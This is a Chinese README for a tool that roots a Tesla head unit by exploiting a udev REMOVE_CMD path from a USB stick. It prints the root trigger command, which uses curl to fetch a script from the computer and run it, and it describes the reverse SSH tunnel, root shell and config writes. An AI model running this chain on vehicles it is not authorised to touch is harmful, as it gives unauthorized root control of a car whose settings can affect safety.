# 车机 Root SSH（参考 tesla-rootssh）

参考 [SZK01010101010101/tesla-rootssh](https://github.com/SZK01010101010101/tesla-rootssh) 的协议与功能，用纯 Python + 单文件 Web UI 重新实现的「特斯拉车机一键 Root + 反向 SSH 通道」。上游是 macOS（SwiftUI）与 Windows（C# WinForms）两套桌面程序；本实现并入了现有工具的顶部第三个标签 **「车机 Root SSH」**，macOS / Windows / Linux 通用，不需要编译。

> 本目录只包含从上游仓库引入的配置候选表 `catalog.tsv`（320 项）以及参考其 `fixip.template.sh` 改写、去掉了品牌痕迹的 `fixip.template.sh` 模板；后端逻辑（`rootssh_kit.py`、`rootssh_ops.py`）与界面均为独立实现。上游仓库未附带 LICENSE，如对外分发请自行评估。

## 一键启动

双击 **`启动 车机 Root SSH.command`**（macOS）或 **`启动 车机 Root SSH.bat`**（Windows），会直接打开「车机 Root SSH」标签（`http://127.0.0.1:8686/?view=rootssh`）。也可以双击主启动器后手动切换标签，或命令行：

```bash
python3 app.py --view rootssh
```

## 它做什么

沿用与 Tesla-CMD / tesla-rootssh 相同的 `udev REMOVE_CMD` 触发链，但全部在界面里点按钮完成：

1. 电脑选一张**与车机同一 Wi-Fi 网段**的网卡（界面显示 IP 与 MAC，默认路由所在私网网卡会标为「首选」）。
2. 选一块**专用 U 盘**（与「U 盘 Root 写入」共用同一套预检与备份：512 B 扇区、MBR、尾部未分配、外置 USB；只写整盘 `N-2` 扇区，不动盘内文件）。
3. 点「**一键制作 U 盘并启动 SSH**」：
   - 生成 `fixip.sh`（内含本工具新生成的 `id_tesla` 公钥、`id_rev` 私钥、电脑 IP/MAC、端口）；
   - 启动本机 HTTP 服务 `0.0.0.0:8000`（只分发 `/fixip.sh`）；
   - 启动本机反向 SSH 服务 `0.0.0.0:2222`（`asyncssh`，只接受 `rev` 用户 + `id_rev` 私钥，只允许转发 `127.0.0.1:2200/2201`）；
   - 通过现有写入通道把触发命令写入 U 盘 `N-2` 扇区（自动备份原扇区、弹管理员授权、逐字节回读校验）。
4. 把 U 盘插到车机 USB 口，等 3~5 秒再拔出：车机以 UID 0 执行的触发命令为
   ```sh
   /bin/sh -c 'for H in <电脑IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'
   ```
   （约 200 字节，远低于 474 字节上限。）
5. `fixip.sh` 在车机上：
   - 写入 `authorized_keys`（`id_tesla` 公钥）与 `/home/tesla/.ssh/id_rev`；
   - 启动只监听 `127.0.0.1:2222` 的独立 `sshd`（`PasswordAuthentication no`，仅公钥）；
   - 以 `setsid` 拉起 `/home/tesla/revwatch.sh` 守护进程：若 2222 没起来就重新拉起 `sshd`，并用 `ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@<电脑IP>` 建立反向隧道；优先用 ARP 表里电脑 MAC 对应的当前 IP，再回退 IP 列表；断线每 3 秒重试。
6. 电脑侧隧道 `127.0.0.1:2200` 连通后（状态栏显示「车机隧道 2200：已连通」），可点「进入 Root SSH」打开本机终端，或直接使用 ②~⑤ 页。

车机侧文件：`/home/tesla/fixip.sh`、`revwatch.sh`、`revwatch.log`、`.ssh/{authorized_keys,id_rev,sshd_tesla.conf}`；`/tmp/rev_res.txt`、`/tmp/sshd_tesla.log`、`/tmp/revwatch.pid`。

## 五个页签

| 页签 | 能做什么 |
| --- | --- |
| **① U 盘 / SSH 通道** | 选网卡（IP/MAC）与 U 盘 → 一键制作 / 只启动 SSH 通道 / 进入 Root SSH / 停止后台服务；扇区检查（读取并解析 U 盘 `N-2` 扇区当前命令）、恢复 U 盘原扇区；右侧显示 `asyncssh` 依赖、HTTP / 反向 SSH / 隧道状态、当前 SSH 命令、运行日志 |
| **② 车机配置开关** | 隧道连通后自动调用车机 `/usr/local/bin/ldvs` 拉取全量配置并与内置 320 项候选表合并展示真实当前值；支持搜索键名 / 中文说明 / 模块、按类别与模块筛选、只看已改动；选中后可「打开 (true)」「关闭 (false)」或写入自定义值（走 `sdv` 并回读校验）；写前把旧值记入 `config_changes.csv`，初读值保存在 `initial_config.json`，支持「还原此项」「一键还原初读值」「导出 CSV」「探测 sdv / ldvs」。车机离线时只能浏览内置默认值，不能写入 |
| **③ 自定义命令** | 单行命令经 `ssh root@127.0.0.1 -p 2200` 在车机上执行，输出与报错实时回显（流式轮询），默认 120 秒超时，可随时停止；↑ / ↓ 翻历史；内置系统信息、磁盘、内存、`ldvs`、`uptime/uname` 等快捷命令 |
| **④ 文件管理** | 默认 `/home/tesla`，可浏览目录、进入上一级、输入绝对路径跳转；双击目录进入、双击文本文件打开到编辑器（上限 1 MB）；保存前自动把原文件复制为 `.bak`，可「还原 .bak」；支持上传（≤ 8 MB）与导出选中文件（≤ 8 MB）；路径必须为绝对路径，经 `posixpath.normpath` 归一化 |
| **⑤ AI 帮改** | 用你自己的 OpenAI 兼容中转（`/v1` 地址、API Key、模型名，仅保存在本机 `rootssh_runtime/ai_config.json`，界面只显示掩码）。输入需求后，AI 只从 320 项内置候选里挑选并给出建议值，**不能直接改车机**；每项建议值可手动修改，勾选后点「确认写入」逐项走 `sdv` + 回读校验并记录结果。未配置 AI 时自动回落为本地关键词匹配（同样只给候选）。建议值规则：语言类 → `en_US`，禁用/关闭类 → `false`，其余 → `true` |

## 端口与依赖

| 项目 | 位置 | 说明 |
| --- | --- | --- |
| 界面 / API | 电脑 `127.0.0.1:8686`（被占用自动顺延） | 只监听本机回环 |
| HTTP 分发 | 电脑 `0.0.0.0:8000` | 只响应 `GET /fixip.sh`（与 `GET /`），供车机下载；可用环境变量 `ROOTSSH_HTTP_PORT` 修改 |
| 反向 SSH 服务 | 电脑 `0.0.0.0:2222` | 仅 `rev` 用户 + `id_rev` 公钥；只允许请求 `127.0.0.1/::1` 的 `2200/2201` 端口转发；可用 `ROOTSSH_REV_PORT` 修改 |
| 反向隧道 | 电脑 `127.0.0.1:2200`（备用 `2201`） | 转发到车机 `127.0.0.1:2222` |
| 车机独立 sshd | 车机 `127.0.0.1:2222` | 只监听回环，公钥认证，`PermitRootLogin yes` |
| 可选依赖 | `asyncssh` | 反向 SSH 服务需要；界面「安装 asyncssh」会执行 `python -m pip install --target rootssh_runtime/pydeps asyncssh`（约 18 MB，不污染系统 Python，需要联网）。不装时 HTTP:8000 仍可用，但反向 SSH / 隧道不可用 |

运行时可覆盖的环境变量：`ROOTSSH_RUNTIME`（默认 `rootssh_runtime/`）、`ROOTSSH_HTTP_PORT`、`ROOTSSH_REV_PORT`。

## 运行时文件

`rootssh_runtime/` 已加入 `.gitignore`，每次运行自动生成，删除后密钥会重新生成（旧 U 盘随之失效，需要重新制作）：

| 路径 | 内容 |
| --- | --- |
| `keys/id_tesla`、`id_tesla.pub` | 登录车机用的密钥对（`ssh -i … -p 2200 root@127.0.0.1`） |
| `keys/id_rev`、`id_rev.pub` | 车机反向隧道用的密钥对（只允许建立 `2200/2201` 转发） |
| `keys/host_rev_key`、`host_rev_key.pub` | 本机反向 SSH 服务的主机密钥 |
| `fixip.sh`、`fixip_meta.json` | 当前要分发给车机的脚本及元信息（IP/MAC/生成时间） |
| `agent_srv.log`、`rev_ssh.log` | HTTP 分发与反向 SSH 服务日志 |
| `backups/initial_config.json` | 首次读取到的车机配置初读值（用于还原） |
| `backups/config_changes.csv` | 每次配置写入记录：时间、键、旧值、新值、是否成功、备注 |
| `exports/` | 「导出 CSV」生成的配置表 |
| `ai_config.json` | AI 中转配置（含 API Key，明文保存在本机，权限 `0600`，不要提交或分享） |
| `pydeps/` | 一键安装的 `asyncssh` 及其依赖 |

## 安全设计

- 界面与 API 只监听 `127.0.0.1`；外部可达的只有 `:8000`（只返回 `fixip.sh`，不暴露文件系统）与 `:2222`（只接受 `rev` 用户 + `id_rev` 公钥，且端口转发白名单仅 `127.0.0.1:2200/2201`）。
- 每次安装都生成新的密钥；`fixip.sh` 运行时只写入 `/home/tesla/.ssh` 与 `/tmp`，不改系统分区。
- 写 U 盘仍走与主工具相同的 `helper.py` 提权通道：服务端重新计算负载、二次校验 512 B 扇区 / MBR / 尾部未分配 / 不在分区内，先备份原 `N-2` 扇区再写，写完回读 SHA-256；同一 U 盘有未恢复记录时拒绝重复写入。
- 配置写入只允许内置候选表中的键，值必须是合法可打印单行文本；写入后立即回读比对（布尔等价如 `1` 与 `true` 视为一致），不一致会明确报错并记入 CSV。
- 文件保存与上传都先备份 `.bak`；远程路径必须为绝对路径且归一化，拒绝空字节 / 换行等控制字符。
- AI 只负责「从候选表里挑条目 + 建议值」，所有写入都要在界面勾选并确认，且仍走 `sdv` + 回读校验；不配置 AI 时不会发起任何外部请求。
- 接口均带请求体大小上限与参数校验；`/api/rootssh/files/*` 的读取为只读操作，路径由用户显式输入且必须是绝对路径。

## 已知限制与注意

- **未在真车 / 真实特斯拉固件上验证**。当前验证是在 Debian 容器里模拟车机（`sshd` + 假 `ldvs`/`sdv`）跑通整条链路；真车首次使用请驻车、逐项确认，先做只读操作（状态、配置读取）再尝试写入。
- 车机与电脑必须在**同一可互通 Wi-Fi / 局域网**（没有 AP 隔离）。换 Wi-Fi 或电脑 IP 变化后需要重新「一键制作」U 盘；公共 Wi-Fi 或不可信网络不要使用（HTTP 分发与隧道均为明文/局域网直连，建议只在可信家庭网络使用）。
- 触发依赖固件仍存在 `REMOVE_CMD` 路径（`2026.38.5.13` 起已修复，见主 README）；车机重启后 `/tmp` 下的 `sshd`/`revwatch` 需重新插拔 U 盘触发，`revwatch.sh` 本身不会开机自启。
- `ldvs` / `sdv` 是车机原有工具，部分派生配置重启后可能被车机自动恢复；改动前请记录初读值，改完可用「一键还原初读值」恢复。
- 命令与文件管理均为 **root 权限**，不要改与行车安全相关的配置，不要在行驶中使用；不要用于解除行车限制、里程 / 订阅等违规用途。
- AI 输出可能不准确：只会从 320 项候选里选，写入前请逐项确认建议值；API Key 明文保存在本机 `rootssh_runtime/ai_config.json`，请勿把该目录提交或发给他人。
- 上游仓库的候选表按公开资料整理，具体某个键在您的车型 / 固件上是否生效，以实车 `ldvs` 输出为准。

## 排障

| 现象 | 处理 |
| --- | --- |
| 服务状态显示「缺少 asyncssh」 | 点「安装 asyncssh」（需要联网，装到 `rootssh_runtime/pydeps`，不修改系统 Python）；或手动执行界面提示的 pip 命令后重启本工具 |
| 一键制作提示「写入 U 盘失败」 | 看界面报错：授权被取消、U 盘未通过预检、U 盘有未恢复写入记录（先点「恢复 U 盘原扇区」）、或磁盘被占用 |
| 隧道一直未连通 | ① 确认车机与电脑同网段、可互访：浏览器打开 `http://<电脑IP>:8000/fixip.sh` 应能下载；② 确认电脑防火墙允许 8000 / 2222 入站；③ 查看车机上 `/home/tesla/revwatch.log`（可通过 ④ 文件管理或重新获取 shell 查看）；④ 确认手机热点 / 路由器未开启 AP 隔离；⑤ 换 Wi-Fi 后需重新制作 U 盘 |
| 车机重启后隧道断开 | 重新插拔专用 U 盘触发一次（`/tmp` 下的 sshd 与 revwatch 随重启消失） |
| 「进入 Root SSH」打不开终端 | 本机需有 `ssh` 客户端；也可以复制界面右侧的 SSH 命令手动执行 |
| 配置列表为空 / 显示的是默认值 | 说明隧道未连通或车机无 `ldvs`，此时处于离线只读状态，不能写入；连上后点「重新读取」 |
| 写入配置提示「回读不一致」 | 车机可能忽略/改写了该键，或该键是只读派生项；记录在 `rootssh_runtime/backups/config_changes.csv`，可用「还原此项」或「一键还原初读值」 |
| 端口被占用 | 界面端口自动顺延；8000 / 2222 可用 `ROOTSSH_HTTP_PORT` / `ROOTSSH_REV_PORT` 修改后重启服务 |

## HTTP API（供二次开发 / 调试）

所有接口均为 `POST`（除状态类），请求/响应为 JSON，仅监听 `127.0.0.1`：

- 通道：`/api/rootssh/nics`、`/api/rootssh/start`、`/api/rootssh/stop`、`/api/rootssh/make-usb`、`/api/rootssh/inspect`、`/api/rootssh/restore`、`/api/rootssh/open-terminal`、`/api/rootssh/install-deps`；状态类 `GET /api/rootssh/status`、`GET /api/rootssh/config`（内置候选表）
- 配置：`/api/rootssh/config/{dump,write,restore,restore-all,export,probe}`
- 命令：`/api/rootssh/exec`、`/api/rootssh/exec/stop`、`GET /api/rootssh/exec/status?id=…`
- 文件：`/api/rootssh/files/{list,read,save,restore,upload,download}`
- AI：`/api/rootssh/ai/{config,test,match,write}`

`/api/state` 的 `rootssh` 字段聚合了网卡、服务状态、依赖、fixip 元信息、AI 配置（脱敏）与隧道状态。

## 测试

```bash
python3 -m unittest tests.test_rootssh_kit tests.test_rootssh_ops tests.test_rootssh_api -v
```

- `tests/test_rootssh_kit.py`：网卡/私网判断、密钥生成与权限、触发命令字节上限、`fixip.sh` 渲染与占位符、HTTP 分发、反向 SSH 服务（有 `asyncssh` 时实际起服务并用 `ssh -R` 建隧道，验证端口白名单）、N-2 扇区检查与识别触发命令。
- `tests/test_rootssh_ops.py`：候选表、`ldvs`/`sdv` 解析与转义、配置读写回读校验与还原、CSV 日志、命令作业、文件列表/读写/`.bak`/上传下载与路径校验、AI 配置脱敏、本地匹配、AI 结果解析与逐项写入。
- `tests/test_rootssh_api.py`：各 API 路由的参数校验、错误码与脱敏（不依赖真实 sudo / 网络 / 车机）。

无 `asyncssh` 环境会自动跳过那一项实机隧道用例；在已安装 `asyncssh` 的环境（或 `PYTHONPATH=rootssh_runtime/pydeps`）下会完整执行。
